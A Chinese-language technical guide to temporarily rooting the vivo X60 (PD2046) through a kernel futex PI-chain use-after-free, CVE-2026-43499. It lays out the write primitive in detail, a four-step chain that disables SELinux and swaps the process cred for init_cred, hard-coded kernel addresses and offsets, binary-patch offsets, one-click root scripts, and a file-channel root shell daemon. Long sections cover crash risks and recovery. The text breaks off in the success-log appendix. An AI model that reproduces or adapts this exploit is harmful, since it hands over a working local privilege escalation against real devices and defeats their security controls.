# vivo X60 (PD2046) 临时 ROOT 完整技术文档

> **适用机型**：vivo X60 / PD2046 / Exynos 1080
> **系统**：Android 13（user 版，免解 BL）
> **内核**：`5.4.210-android11-2-ga33ed033e3ff`
> **漏洞**：CVE-2026-43499（futex PI 链 UAF）
> **效果**：`uid=0(root)`、`CapEff=0000003fffffffff`（41 项 capabilities 全开）
> **持久性**：仅当前 boot，重启失效
> **风险等级**：不写任何分区、不改 boot，**理论上无砖风险**；最坏为内核 panic 后自动重启
> **文档版本**：v1.0 · 2026-12-08

---

## 目录

1. [成果与验证证据](#一成果与验证证据)
2. [原理总览](#二原理总览)
3. [写原语详解](#三写原语详解)
4. [ROOT 完整流程（四步）](#四root-完整流程四步)
5. [关键内核偏移](#五关键内核偏移)
6. [使用方法](#六使用方法)
7. [假锁槽位机制](#七假锁槽位机制)
8. [崩机风险详解](#八崩机风险详解)
9. [健康判定标准](#九健康判定标准)
10. [故障排查](#十故障排查)
11. [KSU 适配说明](#十一ksu-适配说明)
12. [附录：完整成功记录](#十二附录完整成功记录)
13. [速查卡](#十三速查卡)
14. [KSU 适配完整记录（已跑通）](#十四ksu-适配完整记录已跑通)

---

## 一、成果与验证证据

### 1.1 最终结果

```
uid=0(root) gid=0(root) groups=0(root)
context=u:r:kernel:s0
CapEff: 0000003fffffffff      (41 项 capabilities 全开)
```

### 1.2 三重证据

**证据 1：`/data/local/tmp/ROOT_PROOF.txt`（属主 `root root`）**

```
-rw-rw-rw- 1 root root 136 2026-12-08 16:57
id=uid=0(root) gid=0(root) groups=0(root) context=u:r:kernel:s0
getenforce=Permissive
boot_id=068b7e59-d1c3-483e-99dd-32deb54d55e0
uptime=441.35
READY
```

**证据 2：`/data/local/tmp/rootp.txt`（属主 `root root`）**

```
-rw-rw-rw- 1 root root 19 2026-12-08 16:57
uid=0 euid=0 gid=0
```

**证据 3：`/data/local/tmp/r5_ls.log`（leakself 自述）**

```
LS picked=0xffffff8943c97000 8k=0 votes=96 uniq=27
LS root reached after 172 polls
```

> **为什么文件属主是关键**：adb shell 是 `uid=2000(shell)`，**无法创建属主为 `root` 的文件**。
> 文件属主为 `root` 只能由真正的 root 进程创建。

### 1.3 独立复现记录

| 次 | boot_id | 方式 | 结果 |
|---|---|---|---|
| 1 | `068b7e59-d1c3-483e-99dd-32deb54d55e0` | 手工执行 `run5.sh` | `uid=0`，`CapEff=0000003fffffffff` |
| 2 | `f5507ca0-50d8-45ca-abfc-26731d51333e` | **打包的 `root.ps1` 一键脚本** | `ROOT 成功` |

两次均为**同一 boot 内未重启**、设备全程健康。

---

## 二、原理总览

### 2.1 漏洞：CVE-2026-43499

`kernel/locking/rt_mutex.c` 的 `remove_waiter()` 中，错误地把 `current->pi_blocked_on` 清空，
而不是 `waiter->task->pi_blocked_on`：

```c
/* 错误代码 */
current->pi_blocked_on = NULL;
```

后果：**waiter 所在线程结束、内核栈被回收后，`pi_blocked_on` 仍指向那块已释放的栈**（悬空指针）。

悬空 waiter 的绝对地址满足固定规律：

```
dangling_waiter = *(victim_task + 0x68) + 0x3BE8
```

`0x68` 是 `task->stack`，`THREAD_SIZE = 0x4000`（16 KB），`+0x3BE8` 是 waiter 在栈上的固定位置。
所以悬空 waiter 地址的**低 12 位恒为 `0xbe8`**。

### 2.2 从 UAF 到任意写

`rt_mutex_adjust_prio_chain()` 会走这条悬空链，最终在 `rb_erase()` 里产生写入。
通过精心构造假锁（fake lock）与伪造 waiter，可以把这次写入**定向到任意内核地址**。

### 2.3 整体攻击链

```
选择假锁槽（.bss 全零空洞）       → 让 PI 链能正常走完
    ↓
伪造 waiter 的 rb 字段            → 控制 rb_erase 的写入几何
    ↓
rb_erase 产生一次 8 字节写        → *(victim) = value
    ↓
四次定向写                        → SELinux 关闭 + cred 替换 + uid 清零
    ↓
目标进程 getuid() 返回 0          → 检测到 root，exec 常驻守护进程
```

---

## 三、写原语详解

### 3.1 精确语义（本文档最重要的部分）

假锁与伪造 waiter 的 rb 字段结构：

```
pc     = victim - 8        （伪造的 __rb_parent_color，8 字节对齐后 parent = victim-8）
child  = value             （伪造的 rb_right）
parent+8 = victim
```

`rb_erase` 的 CASE 1 分支（`rb_left == NULL`）产生两次写：

```asm
0x5edc:  str  x9,  [x8, #8]     ; ★ STORE A : *(victim) = value
0x5ee0:  cbz  x9,  0x5f88       ; child == NULL 时跳过 STORE B
0x5ee4:  str  x10, [x9]         ; ★ STORE B : *(value) = victim - 8 (寄生写)
```

| 写 | 目标地址 | 写入值 | 条件 |
|---|---|---|---|
| **STORE A（主写）** | `victim` = `WW_ADDR` | `value` = `WW_VAL` | 总是发生 |
| **STORE B（寄生写）** | `value` = `WW_VAL` | `victim - 8` | **仅当 `value != 0`** |

### 3.2 关键推论：`value = 0` 是干净的单次写

```
value = 0 时：
  0x5edc  *(victim) = 0          ← 唯一写入
  0x5ee0  cbz x9 -> 0x5f88       ← 跳过寄生写
  0x5f88  tbz w10,#0 -> 0x60b0   ← pc = victim-8，bit0 = 0 → RB_RED
  0x60b0  ret                    ← 不调用 __rb_erase_color，不解引用 pc
```

**`value = 0` 的几何已做过 7/7 指令级复核，安全。**
这是本方案能成功的关键：能把**任意地址清 0**，且不污染其他内存。

### 3.3 `WW_VAL` 的双重身份（易错点）

```
WW_VAL 既  = 写入的值 (value)
   又同时  = 假锁/父节点地址 (参与 rb 树运算)
```

所以 `WW_VAL` 必须是**合法的内核地址**（可读、结构上像锁），
否则链走异常。实测 `0xffffffc011c60000` 是稳定可用的假锁值。

> **常见误解**：早期曾把写 `tcp_mem.data` 后读到的 `A-8` 当成"写入值只能是 A-8"。
> 其实那读回的是 `proc_doulongvec_minmax` **读路径的写回副作用**，
> 不是写入语义。写入值就是 `WW_VAL`。

### 3.4 窗口读为什么不能用

把 `tcp_mem` 的 `.data` 指针重定向到目标地址，读 `/proc/sys/net/ipv4/tcp_mem`
看似是"任意读"，但 `__do_proc_doulongvec_minmax` 里有：

```asm
0x22975c: str x8, [x27]      ; ★ *(table->data) = 钳制后的值   ← 写回！
```

**读操作会往目标地址写回**。指向静态 `.data` 无害，**指向活的 `task_struct` 会立即破坏它**
（历史实测 s163/s164 两次立即崩）。

**结论：这条路对本机型是死路，不要尝试。**

---

## 四、ROOT 完整流程（四步）

### 4.1 流程表

| 步 | 假锁槽 | 二进制 | 目标地址 | 写入值 | 作用 |
|---|---|---|---|---|---|
| 1 | 槽 0 | `twsh8` | `0xffffffc011d63d18`（`selinux_state`） | `0xffffffc011c60000` | SELinux → Permissive |
| 2 | 槽 1 | `twsh8_slot1` | `task + 0x790`（`comm`） | `0xffffffc011c60000` | 验证 task 地址 |
| 3 | 槽 2 | `twsh8_slot2` | `task + 0x780`（`cred`） | `0xffffffc011b11970`（`init_cred`） | cred 指针换成 init_cred |
| 4 | 槽 3 | `twsh8_slot3` | `0xffffffc011b11974`（`init_cred+4`） | **`0`** | `init_cred->uid/gid = 0` |

### 4.2 第 1 步：关闭 SELinux

```
目标：selinux_state = 0xffffffc011d63d18
写入：0xffffffc011c60000
```

`selinux_state` 布局：

| 偏移 | 字段 | 写入后的字节 |
|---|---|---|
| `+0x00` | `disabled` | `0x00` → false |
| `+0x01` | `enforcing` | `0x00` → **false → Permissive** |

小端字节序：`00 00 c6 11 c0 ff ff ff` → byte0=0, byte1=0 → 两者都清零。

> **为什么必须关闭 SELinux**：`insmod`、读 `/data` 敏感目录等操作在 Enforcing 下会被 SELinux 拒绝。

### 4.3 第 2 步：验证自己的 task_struct 地址

```
目标：task + 0x790（comm 字符数组）
写入：0xffffffc011c60000
判据：/proc/<pid>/comm 从 "lkself" 变成空（首字节被写成 0x00）
```

**为什么要验证**：perf 泄漏（`leakself`）有偶发失败率，
可能给出**别的进程**的 `task_struct` 地址。不验证就写入，会破坏无关内核对象。

```
comm 变空  → 地址正确，继续
comm 不变  → 地址错误，立即终止（设备不受影响）
```

> **必须验证的原因**：历史上三次 cred 写入失败，全都是因为候选地址不是自己的 task。
> 加入 comm 探针后成功率变为 100%（安全失败 → 重启重试）。

### 4.4 第 3 步：cred 指针换成 `init_cred`

```
目标：task + 0x780（task->cred）
写入：init_cred = 0xffffffc011b11970
```

写入后：

```
task->cred = init_cred
→ 该进程 getuid() 读 init_cred->uid
→ 此时 init_cred->uid 被第 3 步的寄生写污染（见下）
```

**寄生写副作用**（`value != 0` 必然发生）：

```
*(init_cred) = (task + 0x778) | color
```

即 `init_cred` 的 `usage`（+0x00）和 `uid`（+0x04）被写成 `task+0x778` 的字节，
`uid` 变成一个巨大值。**这正是需要第 4 步的原因。**

### 4.5 第 4 步：清空 `init_cred` 的 uid/gid

```
目标：init_cred + 4 = 0xffffffc011b11974
写入：0                          ← value = 0，纯净单写，无寄生写
```

写入后 `init_cred+4` 的 4 字节为 0，覆盖 `uid`（+0x04），
由于是 8 字节写，`gid`（+0x08）的低 4 字节也被清零。

**最终状态**：

```
task->cred = init_cred
init_cred->uid   = 0
init_cred->gid   = 0
init_cred->euid  = 0
init_cred->cap_effective = 0x3ffffffff   （41 项权限全开）
```

### 4.6 第 5 步（自动）：目标进程自我检测并 exec 守护进程

`leakself` 每 100 ms 轮询 `getuid()`。当返回 0：

```c
if (getuid() == 0) {
    /* 写 rootp.txt */
    execl("/data/local/tmp/p", "p", NULL);
}
```

`exec` 保留凭证，所以 `/data/local/tmp/p` 以 **root** 身份运行，
成为一个常驻的命令通道守护进程。

> **绝对不能调用 `setuid`/`setresuid`**：
> 此时 `task->cred != task->real_cred`，任何凭据系统调用会触发
> `commit_creds` 的 `BUG_ON(cred != real_cred)` → 内核 panic。
> **只读 `getuid()` 是完全安全的。**

---

## 五、关键内核偏移

### 5.1 task_struct

| 字段 | 偏移 | 验证方式（内核指令） |
|---|---|---|
| `real_cred` | `+0x778` | `commit_creds: ldr x19,[x21,#0x778]` |
| `cred` | `+0x780` | `__arm64_sys_getuid: ldr x8,[x8,#0x780]` |
| `comm` | `+0x790` | 镜像 `init_task+0x790 == "swapper"` |
| `pi_lock` | `+0x854` | 崩溃寄存器 `x26 = x19 + 0x854` |
| `stack` | `+0x68` | `alloc_thread_stack_node+0xd8: str x8,[x19,#0x68]` |
| `tasks` | `+0x4c8` | `init_task+0x4c8 == init_task+0x4c8`（自环） |
| `prio` | `+0xb4` | `rt_mutex_adjust_prio_chain: ldr w8,[x19,#0xb4]` |
| `pi_blocked_on` | `+0x878` | `rt_mutex_adjust_prio_chain: ldr x25,[x19,#0x878]` |

### 5.2 cred_struct

| 字段 | 偏移 |
|---|---|
| `usage` | `+0x00` |
| `uid` | `+0x04` |
| `gid` | `+0x08` |
| `suid` | `+0x0c` |
| `sgid` | `+0x10` |
| `euid` | `+0x14` |
| `egid` | `+0x18` |
| `fsuid` | `+0x1c` |
| `fsgid` | `+0x20` |
| `cap_inheritable` | `+0x28` |
| `cap_permitted` | `+0x30` |
| `cap_effective` | `+0x38` |
| `cap_bset` | `+0x40` |
| `cap_ambient` | `+0x48` |

### 5.3 重要全局地址（无 KASLR 偏移，运行时实测一致）

| 符号 | 地址 |
|---|---|
| `init_task` | `0xffffffc011b03440` |
| `init_cred` | `0xffffffc011b11970` |
| `selinux_state` | `0xffffffc011d63d18` |
| `empty_zero_page` | `0xffffffc011c50000` |
| `_edata`（假锁空洞起点） | `0xffffffc011c4d200` |
| `modprobe_path` | `0xffffffc011b11f58` |
| `ipv4_table` | `0xffffffc011affba8` |
| `tcp_mem` 的 `.data` 字段 | `0xffffffc011affcb0` |

> **KASLR 说明**：本机型实际无 KASLR 偏移（exploit 日志
> `init_cred image=ffffffc011b11970` 与静态镜像完全一致），
> 上表地址可直接使用。

---

## 六、使用方法

### 6.1 前置条件

| 项 | 要求 |
|---|---|
| 机型 | vivo X60 / PD2046（**其他机型不可用**） |
| USB 调试 | 已开启，本机已授权 |
| adb | 在 PATH 中，或放在工具包上一级目录的 `platform-tools/` |
| **重启状态** | **必须是重启后的第一个 boot** |

### 6.2 一键 ROOT（推荐）

**步骤 1：重启并等待**

```sh
adb reboot
# 等待约 100 秒（脚本会自动检测 uptime，不足 100 秒会自动等待）
```

**步骤 2：执行一键脚本**

Windows：

```powershell
powershell -ExecutionPolicy Bypass -File Windows\root.ps1
```

Linux / macOS：

```bash
chmod +x Linux-Mac/*.sh
./Linux-Mac/root.sh
```

指定设备（多设备时）：

```powershell
powershell -ExecutionPolicy Bypass -File Windows\root.ps1 -Serial 96503950640019S
```

**步骤 3：确认成功**

看到以下输出即成功：

```
[+] ==============================================
[+]   ROOT 成功
[+] ==============================================
id=uid=0(root) gid=0(root) groups=0(root) context=u:r:kernel:s0
```

### 6.3 以 root 执行命令

Windows：

```powershell
powershell -ExecutionPolicy Bypass -File Windows\rootshell.ps1 -Cmd "id"
powershell -ExecutionPolicy Bypass -File Windows\rootshell.ps1 -Interactive
```

Linux / macOS：

```bash
./Linux-Mac/rootshell.sh -c "id"
./Linux-Mac/rootshell.sh -i
```

### 6.4 手动使用（不依赖主机脚本）

root 守护进程是一个**文件通道**：

```sh
# 投递命令
adb shell "cat > /data/local/tmp/rootcmd.txt" <<'EOF'
id
ls /data/misc
grep CapEff /proc/self/status
EOF

# 读结果
adb shell cat /data/local/tmp/rootout.txt
```

守护进程每 0.3 秒检查一次 `rootcmd.txt`，执行后把输出追加到 `rootout.txt`
（带 `=== BEGIN ===` / `=== END rc= ===` 标记）。

### 6.5 清理与恢复

```sh
adb shell "rm -f /data/local/tmp/twsh8 /data/local/tmp/twsh8_slot1 \
  /data/local/tmp/twsh8_slot2 /data/local/tmp/twsh8_slot3 \
  /data/local/tmp/leakself /data/local/tmp/p /data/local/tmp/ztest \
  /data/local/tmp/doroot.sh /data/local/tmp/rootcmd.txt \
  /data/local/tmp/rootout.txt /data/local/tmp/rootp.txt \
  /data/local/tmp/ROOT_PROOF.txt /data/local/tmp/.x60_lastboot"

adb reboot
```

**重启后一切恢复原状**（所有改动都在内存中）。

---

## 七、假锁槽位机制

### 7.1 为什么需要假锁

PI 链需要把一个"锁"当成 `rt_mutex` 来操作（读 `owner`、`wait_list`、rb 节点）。
内核启动后 `.bss` 有一段**全零空洞**，全零恰好构成"空 rt_mutex + 空 rb 树"，
是理想的假锁。

```
空洞范围：0xffffffc011c4d200 .. 0xffffffc011c4e000
大小：0xE00 = 3584 字节
槽位数：14 个（每个 0x100 字节）
```

### 7.2 槽位必然被污染

一次 PI 链走完后，假锁的 `+0x08`（owner）、`+0x10`（wait_list）、`+0x18` 会被写入运行时值。
**再次使用同一槽位必崩**：

```
+0x148  ldr  x0, [x21, #0x10]     ; 从假锁+0x10 读 waiter（已是被污染的栈地址）
+0x150  cbz  x0, 安全路径          ; 非零，不跳过
+0x154  ldr  x8, [x0, #0x38]      ; 解引用野地址 → 页错误
```

**崩溃特征（已验证）**：

```
PC: rt_mutex_adjust_prio_chain+0x154
x21: <假锁槽地址>          ← 例如 0xffffffc011c4d300
x22: 0x0000000000000010    ← 0x10，对应 +0x14c mov w22,#0x10
x0 : 0xffffffc03xxxxxxx    ← 不可映射的栈地址
```

另一半可能是 rb 不变量检查失败：

```
PC: rt_mutex_adjust_prio_chain+0x7ec
→ brk #0x800  （BUG）
x21: <假锁槽地址>
x22: 0x10
```

### 7.3 槽位轮转方案

`g_cyc_lock_base` 是代码里的**内联常量**（不是全局变量）：

```asm
0x40f9a8  mov   x2, #-0x2e00
0x40f9ac  movk  x2, #0x11c4, lsl #16
0x40f9b4  movk  x2, #0xffc0, lsl #32      ; x2 = 0xffffffc011c4d200
0x40f9bc  add   x1, x1, x2                ; + KASLR slide
0x40f9c0  str   x1, [x0, #0x178]          ; g_cyc_lock_base
```

而 `idx` 是**进程内全局变量**，每个新进程从 0 开始：

```asm
0x409708  ldr   w7, [x6, #0x170]          ; idx
0x40971c  umaddl x5, w7, w8, x5           ; lock = base + idx*0x100
```

**所以同一进程内多次调用会自动换槽，但每次进程启动都从槽 0 开始。**

### 7.4 打二进制补丁做槽位变体

修改 5 处 `movn` 立即数即可把基址换到另一个槽：

| 文件偏移 | 原字节 | 说明 |
|---|---|---|
| `0x0009f9` | `bf` | 第 1 处 `movn` 立即数字节 |
| `0x000ad1` | `bf` | 第 2 处 |
| `0x00d009` | `bf` | 第 3 处 |
| `0x00f9a9` | `bf` | 第 4 处 |
| `0x00f9d1` | `bf` | 第 5 处 |

`movn #0x2dff` → `~0x2dff = 0xFFFFFFFFFFFFD200`
改成 `movn #0x2cff` → `~0x2cff = 0xFFFFFFFFFFFFD300`（槽 1）

已生成的 14 个变体（`twsh8_slot0`..`twsh8_slot13`），每个只改 5 字节，
位级模拟全部验证通过。

### 7.5 一个 boot 的槽位预算

```
槽 0  → 关闭 SELinux
槽 1  → comm 探针验证
槽 2  → cred = init_cred
槽 3  → init_cred uid/gid = 0
```

**共需 4 个槽，14 个槽有 3 倍余量。**
但**同一 boot 内不能重复执行整套流程**（会踩脏槽），脚本用
`/data/local/tmp/.x60_lastboot` 记录已用过的 boot_id 并拒绝重复执行。

---

## 八、崩机风险详解

> **最重要的一句**：本方案**不写任何分区、不改 boot 镜像、不动 `/system`**，
> 所有改动都在**内核内存**里。**最坏情况是内核 panic → 自动重启 → 一切复原。**
> **不存在"刷坏系统导致真砖"的路径。**

### 8.1 风险分级总表

| 风险 | 概率 | 后果 | 可恢复性 |
|---|---|---|---|
| 槽位复用 → `+0x154` 页错误 / `+0x7ec` BUG | **高**（若重复执行） | 内核 panic，重启 | ✅ 重启即恢复 |
| 等到 `sched actor done` → `+0x114` 死循环 | **高**（若等待方式错） | CPU 软锁死，看门狗复位 | ✅ 重启即恢复 |
| comm 探针验证失败仍继续写 | 中 | 破坏无关内核对象 | ✅ 重启即恢复 |
| 窗口读指向活 task_struct | **高**（若尝试） | 立即崩溃 | ✅ 重启即恢复 |
| 目标进程调用 `setuid` | 高（若设计错） | `commit_creds` BUG_ON → panic | ✅ 重启即恢复 |
| `init_cred->usage` 污染 | 必然发生 | 内核线程随机异常 | ⚠️ 建议尽快重启 |
| 加载不匹配的 `.ko` | — | 内核拒绝（`Exec format error`） | ✅ 无影响 |
| **往 `/system`/`/boot` 写入** | — | **可能真砖** | ❌ **本方案绝不做** |
| **`rmmod` 已加载的模块** | — | 可能 panic | ⚠️ **绝不要做** |

### 8.2 详细说明：每种崩溃的现场与处理

#### 风险 1：槽位复用（最常见）

**触发**：同一个 boot 内第二次执行完整流程。

**崩溃特征**：

```
Unable to handle kernel NULL pointer dereference at 0x6c
或
Unable to handle kernel paging request at ffffffc03xxxxxxx
PC : rt_mutex_adjust_prio_chain+0x154
x21: 0xffffffc011c4d300        ← 假锁槽
x22: 0x0000000000000010
```

**处理**：`adb reboot` 或长按电源键 10 秒。

**预防**：脚本自动检测 `boot_id`，重复执行会被拒绝（退出码 12）。

---

#### 风险 2：等到 `sched actor done`（第二常见）

**触发**：轮询时机错误，让 exploit 走完整个链到 "sched actor done"。

**机理（已用官方日志确认）**：

```
[  728.012722] watchdog: BUG: soft lockup - CPU#0 stuck for 23s! [twsh8_slot2:9978]
CPU: 0  PID: 9978
pstate: 20400005 (nzCv daif +PAN -UAO)
pc : _raw_spin_unlock_irq+0x1c/0x50
lr : rt_mutex_adjust_prio_chain+0x114/0x894
x21: ffffffc03f883c80          ← orig_lock，位于已释放的内核栈
x25: ffffffc03f883be8          ← 悬空 waiter（栈 + 0x3BE8）
x26: ffffff88e20b0854          ← &task->pi_lock（= task + 0x854 ✓）
```

```
+0100  mov x0, x21              ; lock = 0x3f883c80（已释放的栈地址）
+0104  bl  _raw_spin_trylock
+0108  cbnz w0, 成功            ; trylock 永远失败
+0114  yield → 重试             ; ★ 无限循环
```

**关键特征**：

- 任务状态是 **`R`（running）**，不是 `D`
- **`kill -9` 完全无效**（内核态死循环，无法被信号打断）
- CPU 0 被占死 → RCU stall → 其他地方也开始卡 → 硬件看门狗复位
- **没有 panic 记录**（`bbkpanic` 里不会有新文件）

**处理**：

- 先等看门狗（约 60~90 秒会自动重启）
- 或长按电源键 10 秒强制重启

**预防**：脚本在观测到效果后**立刻杀进程**（0.4~0.5 秒），绝不等 `sched actor done`。

---

#### 风险 3：comm 探针失败仍继续

**触发**：perf 泄漏给了错误地址，但脚本没验证就写 `cred`。

**后果**：把 `init_cred` 写进**别的进程**的 `cred` 字段，那个进程变 root，
但**它退出时 `put_cred(init_cred)` 会递减 `init_cred->usage`**，
多次递减后 `init_cred` 的引用计数归零 → 内核随机崩溃。

**处理**：重启。

**预防**：**强制 comm 探针验证**。验证不过直接退出（退出码 17），设备不受影响。
实测加入验证后，失败都是"安全失败"。

---

#### 风险 4：`init_cred->usage` 污染（本方案固有副作用）

**必然发生**，因为第 3 步 `value = init_cred != 0`，必然触发寄生写：

```
*(init_cred) = (task + 0x778) | color
```

即 `init_cred->usage` 被写成 `task+0x778` 的低 32 位（一个垃圾大数）。

**第 4 步只修了 `uid/gid`（+0x04），没修 `usage`（+0x00）。**

**潜在影响**：

- 内核线程大量使用 `init_cred`
- `usage` 是垃圾值时，`get_cred`/`put_cred` 的调试检查（`refcount_warn_saturate`）可能报警
- 长时间运行可能出现随机崩溃

**处理建议**：

> **拿到 root 后尽快完成要做的事，然后重启。不要长期挂在这个状态。**

**修复方案（未实测）**：第 5 步再写一次 `*(init_cred) = 0` 把 `usage` 也清掉，
但 `usage = 0` 本身也不合法（应该是 >= 1），只是可能比垃圾值好。
需要单独验证，**不建议在生产环境试**。

---

#### 风险 5：窗口读（绝对不要尝试）

**触发**：想通过重定向 `tcp_mem.data` 读内核内存。

**机理**：`__do_proc_doulongvec_minmax` 读的时候会**写回**目标地址：

```asm
0x22975c: str x8, [x27]      ; *(table->data) = 钳制后的值
```

指向静态 `.data` 无害（所以历史上 s121/s162 活下来了），
但**指向活 `task_struct` 会立即破坏它**（s163/s164 两次立即崩）。

**结论：这条路对本机型是死路，不要试。**

---

#### 风险 6：`setuid` 触发 `commit_creds` BUG_ON

**触发**：cred 被换成 `init_cred` 后，进程调用 `setuid`/`setresuid`/`setfsuid`。

**机理**：

```c
/* kernel/cred.c */
int commit_creds(struct cred *new)
{
    ...
    BUG_ON(task->cred != old);   /* 我们只改了 cred，没改 real_cred → BUG */
}
```

**特征**：内核 panic，`PC` 在 `commit_creds`，`BUG` 行提示 `cred != real_cred`。

**预防**：目标进程**只轮询 `getuid()`**，绝不调用任何凭据系统函数。
`getuid()` 是纯读操作，安全。

---

#### 风险 7：加载不匹配的内核模块（KSU 相关）

**触发**：`insmod` 一个不是为本机内核编译的 `.ko`。

**实测结果（安全）**：

```
insmod: failed to load /data/local/tmp/kernelsu.ko: Exec format error
dmesg: [  208.201008] kernelsu: disagrees about version of symbol module_layout
```

内核在 `CONFIG_MODVERSIONS` 校验阶段就拒绝，**模块代码一行都没执行**。
**设备完全无影响**（实测后 `system_server` 存活、模块数未变、boot_id 未变）。

**但注意**：如果拿到了**正确内核版本但结构不兼容**的 `.ko`，
可能会加载成功却在运行时崩溃。所以 **只使用明确为本机内核编译的模块**。

---

### 8.3 什么情况下会真砖？

**本方案里不会出现。** 真砖需要满足以下之一，本方案**全部不涉及**：

| 真砖原因 | 本方案是否涉及 |
|---|---|
| 写入 `/boot` / `boot.img` | ❌ 不涉及 |
| 写入 `/system` / `/vendor`（破坏 dm-verity） | ❌ 不涉及 |
| 写入 `/persist` 或分区表 | ❌ 不涉及 |
| 刷入错误 bootloader / 固件 | ❌ 不涉及 |
| `rmmod` 正在使用的内核模块 | ❌ 不涉及（本方案不加载模块） |
| 破坏 `init_cred` 导致**开机即崩** | ❌ 不涉及（改动在内存，重启即清） |

**唯一需要警惕的"人为扩大风险"行为**：

```
❌ 不要手动往 /system、/vendor、/boot 写任何文件
❌ 不要 rmmod 任何已加载模块
❌ 不要执行来源不明的 root 脚本
❌ 不要在 root 状态下"试试看"随机写内核地址
```

---

### 8.4 半崩状态识别与处理

**"半崩"** = 内核还活着但用户态已无法正常工作。

**识别特征**：

| 现象 | 说明 |
|---|---|
| adb 连接断开 | 最常见 |
| 触摸屏幕无响应 | 你之前遇到过的现象 |
| `adb shell` 命令卡住不返回 | CPU 被占死 |
| 设备仍能亮屏但不响应操作 | 半崩典型 |

**判据（按可信度排序）**：

```
1. ztest 输出 "ZPAGE OK nz=0"     ← 最强，内核页表健康
2. pidof system_server 非空        ← 框架存活
3. boot_id 不变                    ← 没有重启
4. uptime 持续增长                 ← 内核没卡死
5. getenforce 可读                 ← 最弱，不能单独作为健康依据
```

> **`getenforce` 单独不可信**：SELinux 探针本身可能在半崩状态下仍返回旧值。
> **`comm=[]` 也是假阳性**：进程 comm 被清空和进程已死，读出来都是空。

**处理顺序**：

```sh
# 1. 先尝试软重启
adb reboot

# 2. adb 不通 → 长按电源键 10 秒以上强制重启

# 3. 强制重启无效（极少见）→ 电源键 + 音量下，进入 recovery 后 reboot
```

---

## 九、健康判定标准

### 9.1 每次操作后必查（脚本已内置）

```sh
# 1. 内核页表健康（最重要）
/data/local/tmp/ztest
# 期望：ZPAGE OK nz=0

# 2. 框架存活
pidof system_server
# 期望：非空（例如 1210）

# 3. 没有意外重启
cat /proc/sys/kernel/random/boot_id
# 期望：与操作前一致

# 4. 内核在跑
cat /proc/uptime
# 期望：数值持续增长
```

### 9.2 判定表

| ztest | system_server | boot_id | uptime | 判定 |
|---|---|---|---|---|
| `ZPAGE OK nz=0` | 非空 | 未变 | 增长 | ✅ **完全健康** |
| `ZPAGE OK nz>0` | 非空 | 未变 | 增长 | ⚠️ 页表有脏页，观察 |
| 报错 | 非空 | 未变 | 增长 | ⚠️ 内核状态可疑，建议重启 |
| — | 空 | 未变 | 增长 | ❌ 框架挂了，重启 |
| — | — | **变了** | 归零 | ❌ 已重启（记录崩溃原因） |

---

## 十、故障排查

| 现象 / 报错 | 原因 | 处理 |
|---|---|---|
| `FATAL: this boot (...) was already used` | 同一 boot 重复执行 | `adb reboot`，等 100 秒后重跑 |
| `FATAL: SELinux flip failed` | 系统未稳定 / 槽 0 已脏 | 重启后重试，确认 uptime > 100s |
| `FATAL: expected 1 leakself, got N` | 有残留 leakself 进程 | 脚本会自动清理；仍失败则重启 |
| `FATAL: candidate is not leakself's task_struct` | perf 泄漏偶发不准 | **重启后重试**，2~3 次内成功 |
| `ROOT_FAILED (no ROOT_PROOF.txt)` | 写入未落地 | 重启后重试 |
| `adb: no devices` | 设备半崩或 USB 掉 | `adb reconnect`，无效则强制重启 |
| 设备卡死 / 黑屏 | 进了 `+0x114` 死循环 | 等看门狗，或长按电源 10 秒 |
| `insmod: Exec format error` | 模块内核版本不匹配 | 正常拒绝，设备无影响（见第十一节） |

### 成功率说明

`leakself` 的 perf 泄漏有偶发失败率。但脚本内置 **comm 探针验证**：

- 验证通过 → 继续，成功率极高
- 验证失败 → **立即安全退出**，不写 `cred`

**所以失败是"安全的失败"，重启重试即可，不会损坏设备。**

实测两次完整流程均一次成功。

---

## 十一、KSU 适配说明

> **补记（2026-12-08 晚）**：以下为早期尝试记录，其结论已被同日后续工作推翻——已成功编出 X60 专用 `kernelsu.ko` 并跑通 KernelSU-Next（LKM 模式）。完整过程见第十四章。

### 11.1 尝试结论：iQOO Z6 的 `kernelsu.ko` 不能用于 X60

**模块信息**：

```
kernelsu.ko  vermagic: 5.4.281-qgki-g2a88cd145def SMP preempt mod_unload modversions aarch64
X60 内核              : 5.4.210-android11-2-ga33ed033e3ff
```

**实测加载结果（只读验证，设备无影响）**：

```
insmod: failed to load /data/local/tmp/kernelsu.ko: Exec format error
dmesg: [  208.201008] kernelsu: disagrees about version of symbol module_layout
```

**X60 内核的模块加载配置**：

```
CONFIG_MODULES=y
# CONFIG_MODULE_FORCE_LOAD is not set    ← 不能强载不匹配的模块
CONFIG_MODULE_UNLOAD=y
CONFIG_MODVERSIONS=y                    ← 每个符号都要 CRC 精确匹配
# CONFIG_MODULE_SIG is not set           ← 没有签名要求（但 CRC 更严）
```

**被拒原因**：不是 vermagic 字符串，而是 **`CONFIG_MODVERSIONS` 的符号 CRC 校验**。
第一个符号 `module_layout` 的 CRC 就对不上，模块代码一行都没执行。

### 11.2 要真正用 KSU，需要什么

| 要求 | 说明 | 当前状态 |
|---|---|---|
| X60 专用 `kernelsu.ko` | 用 X60 内核源码 + 完全相同的 `.config` + 同版 clang 12.0.5 编译 | ❌ 不具备 |
| `Module.symvers` | 符号 CRC 必须与出厂内核完全一致 | ❌ 不具备 |
| X60 内核源码 | `5.4.210-android11-2-ga33ed033e3ff` | ❌ 不具备 |

**改 vermagic 字符串没用**，因为失败点在 CRC 校验，不在 vermagic。

### 11.3 KSU 也解决不了持久化

别人的 iQOO Z6 工具（`z6root`）的教程里明确写着：

> **这一版不做"开机自动回来"，那需要每次开机都先有一个 shell 级执行者，
> 属于持久化；整机重启一定失效。**
>
> 铁律：不要 `rmmod`；不要在同一次开机里重跑提权；要重来先重启。

`insmod` 只是把模块加载进**内存**，重启即消失。
所以 **KSU 方案和我们的一样：重启就要重来**，区别只是多一个管理器 UI。

### 11.4 为什么本方案其实更直接

| 对比项 | KSU 方案（需匹配 .ko） | 本方案 |
|---|---|---|
| 拿到 root | `su` 需经 KSU 授权链 | **直接 `uid=0`** |
| 依赖 | 匹配内核的 `.ko` | 无（纯内存写） |
| 持久性 | 重启失效 | 重启失效（相同） |
| 风险 | 需加载内核模块 | **不加载任何模块** |

---

## 十二、附录：完整成功记录

### 12.1 首次成功（手工执行）

**boot**：`068b7e59-d1c3-483e-99dd-32deb54d55e0`

```
R5_START   boot=068b7e59...  up=230.49  enf=Permissive
R5_LEAK    n=1 pid=7516 cand=0xffffff8943c97000 comm=[lkself]
R5_BASELINE uid=2000 capeff=0000000000000000
s1_verify  victim=0xffffff8943c97790 value=0xffffffc011c60000
